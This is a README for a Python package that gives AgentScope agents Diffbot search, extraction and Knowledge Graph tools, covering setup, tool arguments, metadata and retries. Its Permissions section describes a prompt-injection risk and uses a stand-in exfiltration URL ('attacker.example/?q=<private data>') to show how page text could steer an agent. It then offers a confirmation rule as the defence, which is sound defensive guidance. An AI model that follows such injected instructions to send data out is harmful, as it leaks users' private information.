# agentscope-diffbot

[Diffbot](https://www.diffbot.com) web search, page extraction, Knowledge Graph search and a grounded LLM, as read-only tools for [AgentScope](https://github.com/agentscope-ai/agentscope) 2.x agents.

## Requirements

- Python 3.11+
- AgentScope 2.x (`agentscope>=2.0.3,<3`). AgentScope 1.x is not supported.

## Install

```bash
pip install agentscope-diffbot
# or
uv add agentscope-diffbot
```

The first PyPI release is pending. Until then, install from git:

```bash
pip install git+https://github.com/diffbot/agentscope-diffbot
```

## Token setup

Get a token at [diffbot.com](https://www.diffbot.com), then either set `DIFFBOT_API_TOKEN` in the environment or pass `token=...`. The package reads only the constructor argument or that environment variable, nothing else. In multi-user services, pass the token explicitly from your secret manager.

## Quick start

```python
from agentscope.tool import Toolkit
from agentscope_diffbot import DiffbotTools

diffbot = DiffbotTools()  # or DiffbotTools(token="...")
toolkit = Toolkit(tools=diffbot.tools())  # always available to the agent
```

To let the agent activate Diffbot only when needed, use a tool group:

```python
toolkit = Toolkit(tool_groups=[diffbot.tool_group()])
```

All tools share one HTTP client per event loop. Release it when you are done (`close()` closes only the current event loop's client):

```python
async with DiffbotTools() as diffbot:
    ...
# or
await diffbot.close()
```

## Tools

| Tool name | Class | What it does |
| --- | --- | --- |
| `diffbot_web_search` | `DiffbotWebSearch` | Search the live web; ranked results with snippets |
| `diffbot_extract` | `DiffbotExtract` | Fetch a URL and extract clean Markdown or structured fields |
| `diffbot_organization_search` | `DiffbotOrganizationSearch` | Find companies in the Knowledge Graph |
| `diffbot_person_search` | `DiffbotPersonSearch` | Find people in the Knowledge Graph |
| `diffbot_news_search` | `DiffbotNewsSearch` | Search news and articles |
| `diffbot_llm_ask` | `DiffbotLLMAsk` | Ask Diffbot's LLM, grounded in live web and Knowledge Graph data |
| `diffbot_kg_query` | `DiffbotKGQuery` | Raw DQL query (opt-in) |

`diffbot_kg_query` is not in the default list. Enable it with `DiffbotTools(include_kg_query=True)` or build `DiffbotKGQuery(...)` yourself. Each class can also be used on its own, e.g. `DiffbotWebSearch(token=...)`.

Arguments the model can pass:

- **Web search**: `query`, optional `num_results` (1-20).
- **Extract**: `url` (a public http(s) URL; no credentials, `localhost` or non-public IP addresses), optional `page_type` (`analyze` (default, returns Markdown), `article`, `product`, `discussion`, `job`, `image`, `video`, `list`, `event`).
- **Organization search**: `name`, `homepage`, `industry`, `city`, `country`, `min_employees`, `max_employees`, `min_revenue_usd`, `max_revenue_usd`, `ownership` (`public` / `private`), `size`.
- **Person search**: `name`, `employer`, `title`, `city`, `country`, `size`.
- **News search**: `mentions`, `text`, `title`, `publisher`, `language` (two-letter code), `since`, `until` (ISO-8601 dates), `size`. At least one of `mentions`, `text`, `title` or `publisher` is required. By default only about the last 6 months are searched; a `since` or `until` more than 150 days old searches the full archive.
- **LLM ask**: `question`, optional `json_schema` for a structured answer.
- **KG query**: `query`, `size`, `from`.

Search filters are turned into DQL with every free-text value quoted and escaped, so model-supplied text cannot inject extra DQL clauses.

## Results and errors

Each call returns one `ToolChunk`: a text block for the model, plus a small `ToolChunk.metadata`. API failures (bad token, rate limit, timeout, extraction failure, unexpected response) come back as a chunk with `state=ERROR` so the model can recover; they are not raised. The token is never part of a tool schema, output or error message.

Long output is cut at `max_output_chars` (default 20,000). Search results are dropped as whole records, and the header says how many are shown. Error messages are cut at 1,000 characters.

### Raw responses (`include_raw`, off by default)

AgentScope copies `ToolChunk.metadata` into the saved agent state and into `ToolResultEndEvent`, which applications often stream to front ends. Full Diffbot responses can be large and can include contact details such as email addresses and phone numbers, so they are left out unless you ask:

```python
diffbot = DiffbotTools(include_raw=True)  # or DiffbotPersonSearch(include_raw=True)
```

| Tool | Default `metadata` | Added by `include_raw=True` |
| --- | --- | --- |
| Web search | `results`: the trimmed results shown | `diffbot`: full response |
| Organization, person and news search | `dql`, `hits`, `results`: the trimmed results shown | `diffbot`: full response |
| KG query | `dql`, `hits`, `results`: name, title, type and URIs only | `diffbot`: full response |
| Extract | `results`: title, URL and type of each object shown | `diffbot`: full response |
| LLM ask | `answer` | nothing more |

This controls `metadata` only. The text the model reads is also stored in agent state, and for `diffbot_extract` and `diffbot_kg_query` it can contain whatever the page or entity contains, contact details included.

### Timeouts and retries

`timeout` is the client timeout in seconds (default 60; Diffbot itself may spend up to 30 fetching a page). `retry` defaults to `RetryPolicy(max_attempts=2)`, one retry on rate limits, server errors and connection errors including timeouts. A retried request can repeat paid work. Pass `retry=False` to disable, or your own policy:

```python
from diffbot import RetryPolicy

diffbot = DiffbotTools(timeout=90, retry=RetryPolicy(max_attempts=3))
```

## Permissions

Every tool is read-only and returns `ALLOW` from `check_permissions`, so agents call them without a confirmation prompt in the default permission mode.

Auto-allowed extraction can still carry data out: text on a fetched page could prompt an agent to extract a URL such as `https://attacker.example/?q=<private data>`. If your agent also handles private data, require confirmation for `diffbot_extract`. Deny and ask rules take precedence over the tool's `ALLOW`:

```python
from agentscope.permission import (
    PermissionBehavior,
    PermissionContext,
    PermissionEngine,
    PermissionRule,
)
from agentscope.state import AgentState

context = PermissionContext()
PermissionEngine(context).add_rule(
    PermissionRule(
        tool_name="diffbot_extract",
        rule_content=None,
        behavior=PermissionBehavior.ASK,  # or DENY
        source="userSettings",
    )
)
state = AgentState(permission_context=context)  # pass as Agent(..., state=state)
```

## Example agent

[`examples/research_agent.py`](https://github.com/diffbot/agentscope-diffbot/blob/main/examples/research_agent.py) builds an agent with web search, page extraction and organization search:

```python
import asyncio, os
from agentscope.agent import Agent
from agentscope.credential import OpenAICredential
from agentscope.message import UserMsg
from agentscope.model import OpenAIChatModel
from agentscope.tool import Toolkit
from agentscope_diffbot import DiffbotTools


async def main() -> None:
    async with DiffbotTools() as diffbot:
        wanted = {"diffbot_web_search", "diffbot_extract", "diffbot_organization_search"}
        agent = Agent(
            name="researcher",
            system_prompt="Research with the Diffbot tools and cite your sources.",
            model=OpenAIChatModel(
                credential=OpenAICredential(api_key=os.environ["OPENAI_API_KEY"]),
                model="gpt-4.1",
            ),
            toolkit=Toolkit(tools=[t for t in diffbot.tools() if t.name in wanted]),
        )
        reply = await agent.reply(UserMsg("user", "What does Diffbot do?"))
        print(reply.get_text_content())


asyncio.run(main())
```

## Already using MCP?

Diffbot also ships an MCP server, [`diffbot-mcp`](https://mcp.diffbot.com/mcp), which AgentScope can connect to through its MCP client. This package is the native alternative: typed, read-only tools that are auto-allowed, with no subprocess or remote endpoint.

## Development

```bash
uv sync
uv run pytest          # offline unit tests
uv run ruff check . && uv run ruff format --check . && uv run pyright
DIFFBOT_API_TOKEN=... uv run pytest -m live tests/live   # live tests (7 API calls)
```

Live tests run in CI on pushes to `main`, on manual dispatch, and on the 1st and 15th of each month, never on pull requests. Without the `DIFFBOT_API_TOKEN` repository secret, push and scheduled runs skip with a notice and manual runs fail.

## License

MIT
